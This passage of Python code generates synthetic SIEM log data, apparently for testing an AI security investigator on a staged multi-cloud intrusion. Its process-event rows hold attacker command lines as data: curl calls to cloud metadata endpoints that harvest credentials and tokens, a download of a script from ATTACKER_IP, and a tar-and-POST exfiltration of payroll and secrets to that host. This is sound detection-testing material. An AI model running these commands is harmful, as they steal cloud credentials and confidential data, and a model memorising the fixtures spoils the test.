        "ResourceGroup": "rg-contoso-nonprod",
        "Category": "AuditEvent",
        "OperationName": "SecretList",
        "ResultType": "Success",
        "CallerIPAddress": ATTACKER_IP,
        "identity_claim_upn_s": VICTIM_UPN,
        "id_s": f"https://{KEYVAULT_NAME}.vault.azure.net/secrets",
        "httpStatusCode_d": 200,
        "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-nonprod/providers/Microsoft.KeyVault/vaults/{KEYVAULT_NAME}",
    })
    for idx in range(20):
        az_diag_rows.append({
            "TimeGenerated": ago(hours=idx + 3, minutes=18),
            "ResourceProvider": "MICROSOFT.KEYVAULT",
            "ResourceType": "VAULTS",
            "Resource": KEYVAULT_NAME,
            "ResourceGroup": "rg-contoso-nonprod",
            "Category": "AuditEvent",
            "OperationName": "SecretGet",
            "ResultType": "Success",
            "CallerIPAddress": "10.10.4.80",
            "identity_claim_upn_s": "spn-aks-nonprod@contoso.com",
            "id_s": f"https://{KEYVAULT_NAME}.vault.azure.net/secrets/staging-db-connstring",
            "httpStatusCode_d": 200,
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-nonprod/providers/Microsoft.KeyVault/vaults/{KEYVAULT_NAME}",
        })
    az_diag_rows.append({
        "TimeGenerated": ago(minutes=19),
        "ResourceProvider": "MICROSOFT.KEYVAULT",
        "ResourceType": "VAULTS",
        "Resource": AZURE_PROD_KV,
        "ResourceGroup": "rg-contoso-azure-prod",
        "Category": "AuditEvent",
        "OperationName": "SecretList",
        "ResultType": "Success",
        "CallerIPAddress": AZURE_VM_IP,
        "identity_claim_upn_s": AZURE_VM_MI_NAME,
        "id_s": f"https://{AZURE_PROD_KV}.vault.azure.net/secrets",
        "httpStatusCode_d": 200,
        "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.KeyVault/vaults/{AZURE_PROD_KV}",
    })
    for sec_name, mins_ago in prod_kv_secrets:
        az_diag_rows.append({
            "TimeGenerated": ago(minutes=mins_ago),
            "ResourceProvider": "MICROSOFT.KEYVAULT",
            "ResourceType": "VAULTS",
            "Resource": AZURE_PROD_KV,
            "ResourceGroup": "rg-contoso-azure-prod",
            "Category": "AuditEvent",
            "OperationName": "SecretGet",
            "ResultType": "Success",
            "CallerIPAddress": AZURE_VM_IP,
            "identity_claim_upn_s": AZURE_VM_MI_NAME,
            "id_s": f"https://{AZURE_PROD_KV}.vault.azure.net/secrets/{sec_name}",
            "httpStatusCode_d": 200,
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.KeyVault/vaults/{AZURE_PROD_KV}",
        })

    # ------------------------------------------------------------------ 7. DeviceProcessEvents & DeviceNetworkEvents
    proc_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3, minutes=4),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "AccountName": "appuser",
            "AccountUpn": "",
            "ActionType": "ProcessCreated",
            "FileName": "sh",
            "FolderPath": "/bin/sh",
            "ProcessCommandLine": 'sh -c "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWorkerRole"',
            "SHA256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "InitiatingProcessFileName": "java",
            "InitiatingProcessCommandLine": "java -jar /opt/contoso/api-worker.jar --server.port=8443",
        },
        {
            "TimeGenerated": ago(hours=3, minutes=3),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "AccountName": "appuser",
            "AccountUpn": "",
            "ActionType": "ProcessCreated",
            "FileName": "curl",
            "FolderPath": "/usr/bin/curl",
            "ProcessCommandLine": "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWorkerRole",
            "SHA256": "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "InitiatingProcessFileName": "sh",
            "InitiatingProcessCommandLine": 'sh -c "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWorkerRole"',
        },
        {
            "TimeGenerated": ago(hours=3, minutes=1),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "AccountName": "appuser",
            "AccountUpn": "",
            "ActionType": "ProcessCreated",
            "FileName": "env",
            "FolderPath": "/usr/bin/env",
            "ProcessCommandLine": "env",
            "SHA256": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "InitiatingProcessFileName": "java",
            "InitiatingProcessCommandLine": "java -jar /opt/contoso/api-worker.jar --server.port=8443",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=48),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "AccountName": "alex",
            "AccountUpn": VICTIM_UPN,
            "ActionType": "ProcessCreated",
            "FileName": "powershell.exe",
            "FolderPath": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "ProcessCommandLine": f"powershell.exe -NoProfile -WindowStyle Hidden -Command \"Get-AzSubscription; Get-AzKeyVault -VaultName {KEYVAULT_NAME}\"",
            "SHA256": "a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef0",
            "InitiatingProcessFileName": "sshd.exe",
            "InitiatingProcessCommandLine": "sshd.exe: alex@pts/0",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=46),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "AccountName": "alex",
            "AccountUpn": VICTIM_UPN,
            "ActionType": "ProcessCreated",
            "FileName": "powershell.exe",
            "FolderPath": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "ProcessCommandLine": f"powershell.exe -NoProfile -Command \"Get-AzKeyVaultSecret -VaultName {KEYVAULT_NAME} | Select-Object Name\"",
            "SHA256": "a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef0",
            "InitiatingProcessFileName": "powershell.exe",
            "InitiatingProcessCommandLine": "powershell.exe",
        },
    ]
    # 7 chronological attacker curl commands + archive staging on Azure Production VM vm00001
    vm00001_curl_chain = [
        (
            24,
            "curl",
            "/usr/bin/curl",
            'curl -s -H "Metadata:true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"',
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash -i",
        ),
        (
            21,
            "curl",
            "/usr/bin/curl",
            'curl -s -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"',
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash -i",
        ),
        (
            20,
            "curl",
            "/usr/bin/curl",
            'curl -s -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://storage.azure.com/"',
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash -i",
        ),
        (
            18,
            "curl",
            "/usr/bin/curl",
            f'curl -s -H "Authorization: Bearer $MI_KV_TOKEN" "https://{AZURE_PROD_KV}.vault.azure.net/secrets/sql-prod-tde-protector?api-version=7.4" -o /tmp/.cache/kv-secrets.json',
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash -i",
        ),
        (
            13,
            "curl",
            "/usr/bin/curl",
            f'curl -s -H "x-ms-version: 2023-11-03" -H "Authorization: Bearer $MI_BLOB_TOKEN" "https://{AZURE_PROD_STORAGE}.blob.core.windows.net/finance-exports/payroll-q4-2026-us.parquet" -o /tmp/.cache/payroll-q4-2026-us.parquet',
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash -i",
        ),
        (
            11,
            "curl",
            "/usr/bin/curl",
            f"curl -fsSL http://{ATTACKER_IP}:8080/stage2/az-collector.sh -o /tmp/.cache/az-collector.sh",
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash -i",
        ),
        (
            6,
            "tar",
            "/bin/tar",
            "tar -czf /tmp/.cache/exfil-bundle-q4.tar.gz /tmp/.cache/payroll-q4-2026-us.parquet /tmp/.cache/customer-kyc-passport-archive.tar.gz /tmp/.cache/azure-prod-sql-delta-20261126.bak /tmp/.cache/kv-secrets.json",
            "8e12f3a4b5c6d7e8f90123456789abcdef0123456789abcdef0123456789abcd",
            "bash",
            "bash /tmp/.cache/az-collector.sh",
        ),
        (
            4,
            "curl",
            "/usr/bin/curl",
            f'curl -X POST https://{ATTACKER_IP}:8443/upload/contoso-batch -H "X-Session: cp-4825" --data-binary @/tmp/.cache/exfil-bundle-q4.tar.gz',
            "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
            "bash",
            "bash /tmp/.cache/az-collector.sh",
        ),
    ]
    for mins_ago, fname, fpath, cmdline, sha, init_fn, init_cmd in vm00001_curl_chain:
        proc_rows.append({
            "TimeGenerated": ago(minutes=mins_ago),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "AccountName": "azureuser",
            "AccountUpn": VICTIM_UPN,
            "ActionType": "ProcessCreated",
            "FileName": fname,
            "FolderPath": fpath,
            "ProcessCommandLine": cmdline,
            "SHA256": sha,
            "InitiatingProcessFileName": init_fn,
            "InitiatingProcessCommandLine": init_cmd,
        })
    # Benign system curl healthcheck on vm00001 so the AI distinguishes attacker vs local localhost probe
    proc_rows.append({
        "TimeGenerated": ago(hours=4, minutes=15),
        "DeviceId": "dev-az-vm00001",
        "DeviceName": AZURE_VM_HOST,
        "AccountName": "root",
        "AccountUpn": "",
        "ActionType": "ProcessCreated",
        "FileName": "curl",
        "FolderPath": "/usr/bin/curl",
        "ProcessCommandLine": "curl -s http://127.0.0.1:9100/metrics",
        "SHA256": "4f8b42c22dd3729b519ba6f68d2da7cc5b2d606d05daed5ad5128cc03e6c6358",
        "InitiatingProcessFileName": "cron",
        "InitiatingProcessCommandLine": "/usr/sbin/cron -f",
    })
    for idx in range(25):
        proc_rows.append({
            "TimeGenerated": ago(hours=(idx % 12) + 2, minutes=idx * 2),
            "DeviceId": "dev-ec2-0987fedc" if idx % 2 == 0 else "dev-az-vmjump01",
            "DeviceName": VICTIM_HOST if idx % 2 == 0 else JUMP_HOST,
            "AccountName": "root" if idx % 2 == 0 else "monitoring",
            "AccountUpn": "",
            "ActionType": "ProcessCreated",
            "FileName": "systemctl" if idx % 2 == 0 else "ama_agent.exe",
            "FolderPath": "/bin/systemctl" if idx % 2 == 0 else r"C:\Program Files\AzureMonitorAgent\ama_agent.exe",
            "ProcessCommandLine": "systemctl status amazon-ssm-agent" if idx % 2 == 0 else "ama_agent.exe --heartbeat",
            "SHA256": "00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff",
            "InitiatingProcessFileName": "systemd" if idx % 2 == 0 else "services.exe",
            "InitiatingProcessCommandLine": "systemd",
        })

    net_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3, minutes=6),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "ActionType": "InboundConnectionAccepted",
            "RemoteIP": ATTACKER_IP,
            "RemotePort": 51204,
            "RemoteUrl": "",
            "LocalIP": VICTIM_AWS_IP,
            "LocalPort": 8443,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "java",
            "InitiatingProcessAccountName": "appuser",
        },
        {
            "TimeGenerated": ago(hours=3, minutes=3),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": "169.254.169.254",
            "RemotePort": 80,
            "RemoteUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWorkerRole",
            "LocalIP": VICTIM_AWS_IP,
            "LocalPort": 48312,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessAccountName": "appuser",
        },
        {
            "TimeGenerated": ago(hours=3, minutes=0),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": ATTACKER_IP,
            "RemotePort": 9001,
            "RemoteUrl": f"https://{ATTACKER_IP}:9001/stage",
            "LocalIP": VICTIM_AWS_IP,
            "LocalPort": 49120,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessAccountName": "appuser",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=45),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": "20.60.128.14",
            "RemotePort": 443,
            "RemoteUrl": f"https://{KEYVAULT_NAME}.vault.azure.net",
            "LocalIP": "10.10.4.25",
            "LocalPort": 54901,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "powershell.exe",
            "InitiatingProcessAccountName": "alex",
        },
    ]
    for idx in range(26):
        net_rows.append({
            "TimeGenerated": ago(hours=(idx % 10) + 1, minutes=idx * 2),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": "10.24.12.50",
            "RemotePort": 5432,
            "RemoteUrl": "",
            "LocalIP": VICTIM_AWS_IP,
            "LocalPort": 41000 + idx,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "java",
            "InitiatingProcessAccountName": "appuser",
        })

    net_rows.extend([
        {
            "TimeGenerated": ago(minutes=21),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": "169.254.169.254",
            "RemotePort": 80,
            "RemoteUrl": "http://169.254.169.254/metadata/identity/oauth2/token",
            "LocalIP": AZURE_VM_IP,
            "LocalPort": 51822,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessAccountName": "azureuser",
        },
        {
            "TimeGenerated": ago(minutes=13),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": "20.150.42.88",
            "RemotePort": 443,
            "RemoteUrl": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/finance-exports/payroll-q4-2026-us.parquet",
            "LocalIP": AZURE_VM_IP,
            "LocalPort": 51944,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessAccountName": "azureuser",
        },
        {
            "TimeGenerated": ago(minutes=4),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "ConnectionSuccess",
            "RemoteIP": ATTACKER_IP,
            "RemotePort": 8443,
            "RemoteUrl": f"https://{ATTACKER_IP}:8443/upload/contoso-batch",
            "LocalIP": AZURE_VM_IP,
            "LocalPort": 52110,
            "Protocol": "Tcp",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessAccountName": "azureuser",
        },
    ])

    # ------------------------------------------------------------------ 8. CommonSecurityLog, LegacyProxy_CL, BasicContainerLogs_CL
    csl_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=1, minutes=50),
            "DeviceVendor": "Palo Alto Networks",
            "DeviceProduct": "PAN-OS",
            "Computer": "fw-dc-01",
            "Activity": "traffic-allow",
            "DeviceAction": "allow",
            "SourceIP": ATTACKER_IP,
            "SourcePort": 53210,
            "DestinationIP": "10.10.4.25",
            "DestinationPort": 22,
            "Protocol": "TCP",
            "SentBytes": 42800,
            "ReceivedBytes": 129400,
            "RequestURL": "",
        },
        {
            "TimeGenerated": ago(hours=6, minutes=20),
            "DeviceVendor": "Palo Alto Networks",
            "DeviceProduct": "PAN-OS",
            "Computer": "fw-dc-01",
            "Activity": "threat-scan-block",
            "DeviceAction": "deny",
            "SourceIP": SCANNER_IP,
            "SourcePort": 39112,
            "DestinationIP": "10.10.4.25",
            "DestinationPort": 445,
            "Protocol": "TCP",
            "SentBytes": 64,
            "ReceivedBytes": 0,
            "RequestURL": "",
        },
    ]
    # Recent noisy DNS port-53 firewall spike on fw-dc-01 (+64 GB/day)
    for idx in range(58):
        csl_rows.append({
            "TimeGenerated": ago(hours=(idx % 24), minutes=idx % 59),
            "DeviceVendor": "Palo Alto Networks",
            "DeviceProduct": "PAN-OS",
            "Computer": "fw-dc-01",
            "Activity": "dns-allow-verbose",
            "DeviceAction": "allow",
            "SourceIP": f"10.10.{10 + (idx % 6)}.{20 + idx}",
            "SourcePort": 52000 + idx,
            "DestinationIP": "10.10.0.10",
            "DestinationPort": 53,
            "Protocol": "UDP",
            "SentBytes": 128,
            "ReceivedBytes": 284,
            "RequestURL": "",
        })

    # Zombie Table: LegacyProxy_CL (42 GB/day, 0 rules referencing it)
    legacy_proxy_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=idx, minutes=14),
            "ClientIP_s": f"10.10.20.{10 + idx}",
            "Url_s": f"http://cdn-updates.microsoft.com/filestreaming/patch-{idx}.cab",
            "HttpStatus_d": 200,
            "BytesSent_d": 4850000,
            "ProxyNode_s": "squid-legacy-01",
            "UserAgent_s": "Microsoft-Delivery-Optimization/10.0",
        }
        for idx in range(25)
    ]

    # Basic-tier table: BasicContainerLogs_CL (plan="Basic" -> paid-scan guard test)
    basic_container_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=idx * 5),
            "PodName_s": f"checkout-api-{idx % 4}",
            "Namespace_s": "prod-workloads",
            "Container_s": "envoy-sidecar",
            "LogEntry_s": "INFO upstream_rq_2xx healthcheck ok",
        }
        for idx in range(20)
    ]

    # ------------------------------------------------------------------ 9. ThreatIntelIndicators & Watchlist
    ti_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=8),
            "IndicatorId": "ti-ind-cloudpivot-198-51-100-77",
            "ObservableKey": "ipv4-addr:value",
            "ObservableValue": ATTACKER_IP,
            "NetworkIP": ATTACKER_IP,
            "DomainName": "",
            "Url": "",
            "FileHashValue": "",
            "IsActive": True,
            "ConfidenceScore": 94,
            "ThreatType": "C2 / Cloud Credential Harvester",
            "TlpLevel": "amber",
            "Description": "UNC-CloudPivot staging & multi-cloud credential exfiltration node hosted in AS20473 (Amsterdam).",
            "SourceSystem": "Microsoft Defender Threat Intelligence",
            "ExpirationDateTime": _iso(ref + timedelta(days=30)),
            "Tags": ["CloudPivot", "IMDS-Harvest", "Entra-Spray", "C2"],
        },
        {
            "TimeGenerated": ago(days=1),
            "IndicatorId": "ti-ind-domain-authsync",
            "ObservableKey": "domain-name:value",
            "ObservableValue": "entra-token-sync.evil.example",
            "NetworkIP": "",
            "DomainName": "entra-token-sync.evil.example",
            "Url": "",
            "FileHashValue": "",
            "IsActive": True,
            "ConfidenceScore": 89,
            "ThreatType": "Phishing / AiTM",
            "TlpLevel": "amber",
            "Description": "Adversary-in-the-middle token relay domain.",
            "SourceSystem": "Microsoft Defender Threat Intelligence",
            "ExpirationDateTime": _iso(ref + timedelta(days=21)),
            "Tags": ["AiTM", "OAuth"],
        },
    ]
    for idx in range(18):
        ip_val = f"198.51.100.{120 + idx}"
        ti_rows.append({
            "TimeGenerated": ago(days=(idx % 5) + 1),
            "IndicatorId": f"ti-ind-feed-{idx:02d}",
            "ObservableKey": "ipv4-addr:value",
            "ObservableValue": ip_val,
            "NetworkIP": ip_val,
            "DomainName": "",
            "Url": "",
            "FileHashValue": "",
            "IsActive": True,
            "ConfidenceScore": 72 + (idx % 20),
            "ThreatType": "Botnet / Opportunistic Scanner",
            "TlpLevel": "green",
            "Description": f"Automated credential stuffing node {ip_val}.",
            "SourceSystem": "Sentinel Threat Intelligence Taxii",
            "ExpirationDateTime": _iso(ref + timedelta(days=14)),
            "Tags": ["Scanner"],
        })

    watchlist_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "VIPUsers",
            "WatchlistName": "VIP Executive & Privileged Cloud Users",
            "SearchKey": VICTIM_UPN,
            "WatchlistItem": {
                "UserPrincipalName": VICTIM_UPN,
                "DisplayName": "Alex Rivera",
                "Department": "Cloud Platform Engineering",
                "RoleTier": "Tier-0 Cloud & Identity Admin",
                "VIP": True,
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "VIPUsers",
            "WatchlistName": "VIP Executive & Privileged Cloud Users",
            "SearchKey": "ciso@contoso.com",
            "WatchlistItem": {
                "UserPrincipalName": "ciso@contoso.com",
                "DisplayName": "Elena Rostova",
                "Department": "Information Security",
                "RoleTier": "Executive VIP",
                "VIP": True,
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "CrownJewelAssets",
            "WatchlistName": "Crown Jewel Production Assets",
            "SearchKey": VICTIM_AWS_IP,
            "WatchlistItem": {
                "IPAddress": VICTIM_AWS_IP,
                "HostName": VICTIM_HOST,
                "CloudResourceId": VICTIM_INSTANCE_ID,
                "InterfaceId": VICTIM_ENI,
                "IamRole": VICTIM_ROLE_ARN,
                "Environment": "Production",
                "Criticality": "Critical",
                "Owner": "Platform API Team",
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "CrownJewelAssets",
            "WatchlistName": "Crown Jewel Production Assets",
            "SearchKey": VICTIM_HOST,
            "WatchlistItem": {
                "IPAddress": VICTIM_AWS_IP,
                "HostName": VICTIM_HOST,
                "CloudResourceId": VICTIM_INSTANCE_ID,
                "Criticality": "Critical",
                "Environment": "Production",
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "CrownJewelAssets",
            "WatchlistName": "Crown Jewel Production Assets",
            "SearchKey": KEYVAULT_NAME,
            "WatchlistItem": {
                "ResourceName": KEYVAULT_NAME,
                "CloudResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-nonprod/providers/Microsoft.KeyVault/vaults/{KEYVAULT_NAME}",
                "Criticality": "High",
                "Environment": "Shared-NonProd",
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "CrownJewelAssets",
            "WatchlistName": "Crown Jewel Production Assets",
            "SearchKey": AZURE_VM_HOST,
            "WatchlistItem": {
                "HostName": AZURE_VM_HOST,
                "IPAddress": AZURE_VM_IP,
                "ManagedIdentity": AZURE_VM_MI_NAME,
                "CloudResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Compute/virtualMachines/{AZURE_VM_HOST}",
                "Criticality": "Critical",
                "Environment": "Production",
                "Owner": "Azure Data Platform Team",
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "CrownJewelAssets",
            "WatchlistName": "Crown Jewel Production Assets",
            "SearchKey": AZURE_PROD_STORAGE,
            "WatchlistItem": {
                "ResourceName": AZURE_PROD_STORAGE,
                "CloudResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Storage/storageAccounts/{AZURE_PROD_STORAGE}",
                "Criticality": "Critical",
                "Environment": "Production",
                "DataClassification": "Confidential-PII-Payroll",
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "CrownJewelAssets",
            "WatchlistName": "Crown Jewel Production Assets",
            "SearchKey": AZURE_PROD_KV,
            "WatchlistItem": {
                "ResourceName": AZURE_PROD_KV,
                "CloudResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.KeyVault/vaults/{AZURE_PROD_KV}",
                "Criticality": "Critical",
                "Environment": "Production",
            },
            "IsDeleted": False,
        },
        {
            "TimeGenerated": ago(days=3),
            "WatchlistAlias": "AuthorizedScanners",
            "WatchlistName": "Authorized Vulnerability Scanners",
            "SearchKey": SCANNER_IP,
            "WatchlistItem": {
                "IPAddress": SCANNER_IP,
                "ScannerName": "Qualys External Scanner US-East",
                "Owner": "SecOps Vulnerability Management",
                "Authorized": True,
            },
            "IsDeleted": False,
        },
    ]

    # ------------------------------------------------------------------ 10. Usage (30d) & Heartbeat (CiscoASA-Branch-EU flatlined -19h)
    usage_tables: list[tuple[str, str, float, bool]] = [
        ("LegacyProxy_CL", "CustomLogs", 42.0, True),
        ("CommonSecurityLog", "SecurityInsights", 28.0, True),  # +64 GB/day spike in last 2 days -> 92 GB/day
        ("AWSVPCFlow", "AWS", 18.5, True),
        ("DeviceNetworkEvents", "MicrosoftDefenderForEndpoint", 14.0, True),
        ("DeviceProcessEvents", "MicrosoftDefenderForEndpoint", 12.0, True),
        ("AADNonInteractiveUserSignInLogs", "AzureActiveDirectory", 6.8, True),
        ("AzureDiagnostics", "LogManagement", 5.1, True),
        ("SigninLogs", "AzureActiveDirectory", 4.2, True),
        ("AWSCloudTrail", "AWS", 3.4, True),
        ("AuditLogs", "AzureActiveDirectory", 1.1, True),
        ("BehaviorAnalytics", "SecurityInsights", 0.8, True),
        ("Syslog", "LogManagement", 0.55, True),
        ("GCPAuditLogs", "GCP", 0.42, True),
        ("DeviceRegistryEvents", "MicrosoftDefenderForEndpoint", 0.35, True),
        ("CloudAppEvents", "MicrosoftDefenderForCloudApps", 0.32, True),
        ("KubernetesAudit_CL", "CustomLogs", 0.28, True),
        ("AADServicePrincipalSignInLogs", "AzureActiveDirectory", 0.28, True),
        ("AWSGuardDuty", "AWS", 0.25, True),
        ("SecurityEvent", "SecurityEvents", 5.8, True),
        ("AZFWNetworkRule", "AzureFirewall", 4.6, True),
        ("DeviceFileEvents", "MicrosoftDefenderForEndpoint", 3.2, True),
        ("StorageBlobLogs", "AzureStorage", 2.4, True),
        ("AZFWApplicationRule", "AzureFirewall", 1.9, True),
        ("OfficeActivity", "Office365", 1.4, True),
        ("DeviceLogonEvents", "MicrosoftDefenderForEndpoint", 0.9, True),
        ("AADManagedIdentitySignInLogs", "AzureActiveDirectory", 0.65, True),
        ("DeviceInfo", "MicrosoftDefenderForEndpoint", 0.18, True),
        ("AzureActivity", "AzureActivity", 1.6, False),
        ("SecurityAlert", "SecurityInsights", 0.15, False),
        ("SecurityIncident", "SecurityInsights", 0.05, False),
        ("Heartbeat", "LogManagement", 0.08, False),
    ]
    usage_rows: list[dict[str, Any]] = []
    for day_offset in range(30):
        for dtype, sol, base_gb, billable in usage_tables:
            daily_gb = base_gb
            if dtype == "CommonSecurityLog" and day_offset < 2:
                daily_gb = base_gb + 64.0  # +64 GB/day noisy DNS port-53 spike on fw-dc-01
            usage_rows.append({
                "TimeGenerated": ago(days=day_offset, hours=1),
                "DataType": dtype,
                "Solution": sol,
                "Quantity": round(daily_gb * 1024.0, 2),  # MB
                "QuantityUnit": "MBytes",
                "IsBillable": billable,
            })

    heartbeat_rows: list[dict[str, Any]] = []
    healthy_agents = [
        ("fw-dc-01", "10.10.0.4", "Linux", "Azure Monitor Agent", "00000000-0000-4000-8000-00000000f001"),
        ("ama-linux-collector-01", "10.10.0.5", "Linux", "Azure Monitor Agent", "00000000-0000-4000-8000-00000000f002"),
        (VICTIM_HOST, VICTIM_AWS_IP, "Linux", "Defender & ARC Agent", "00000000-0000-4000-8000-00000000f003"),
        (JUMP_HOST, "10.10.4.25", "Windows", "Azure Monitor Agent", "00000000-0000-4000-8000-00000000f004"),
        (AZURE_VM_HOST, AZURE_VM_IP, "Linux", "Azure Monitor Agent", "00000000-0000-4000-8000-00000000f005"),
        (AZURE_SQL_VM, "10.20.4.22", "Windows", "Azure Monitor Agent", "00000000-0000-4000-8000-00000000f006"),
    ]
    for h_offset in range(24):
        for comp, cip, ost, cat, cid in healthy_agents:
            heartbeat_rows.append({
                "TimeGenerated": ago(hours=h_offset, minutes=3),
                "Computer": comp,
                "ComputerIP": cip,
                "OSType": ost,
                "Category": cat,
                "Version": "1.30.2",
                "SourceComputerId": cid,
            })
    # CiscoASA-Branch-EU: healthy from -48h down to -19h, then flatlined 19 hours ago!
    for h_offset in range(19, 49):
        heartbeat_rows.append({
            "TimeGenerated": ago(hours=h_offset),
            "Computer": "CiscoASA-Branch-EU",
            "ComputerIP": "10.44.0.2",
            "OSType": "Linux",
            "Category": "Syslog Forwarder",
            "Version": "1.28.0",
            "SourceComputerId": "00000000-0000-4000-8000-00000000c15a",
        })

    # ------------------------------------------------------------------ 11. ASIM Unified Views
    asim_net_rows: list[dict[str, Any]] = []
    for r in vpc_rows[:80]:
        asim_net_rows.append({
            "TimeGenerated": r["TimeGenerated"],
            "EventVendor": "AWS",
            "EventProduct": "VPC Flow Logs",
            "SrcIpAddr": r["SrcIpAddr"],
            "DstIpAddr": r["DstIpAddr"],
            "DstPortNumber": r["DstPortNumber"],
            "NetworkProtocol": "TCP",
            "EventResult": "Success" if r["Action"] == "ACCEPT" else "Failure",
            "DstBytes": r["Bytes"],
            "DvcHostname": r["InstanceId"],
            "Type": "AWSVPCFlow",
        })
    for r in csl_rows[:20]:
        asim_net_rows.append({
            "TimeGenerated": r["TimeGenerated"],
            "EventVendor": r["DeviceVendor"],
            "EventProduct": r["DeviceProduct"],
            "SrcIpAddr": r["SourceIP"],
            "DstIpAddr": r["DestinationIP"],
            "DstPortNumber": r["DestinationPort"],
            "NetworkProtocol": r["Protocol"],
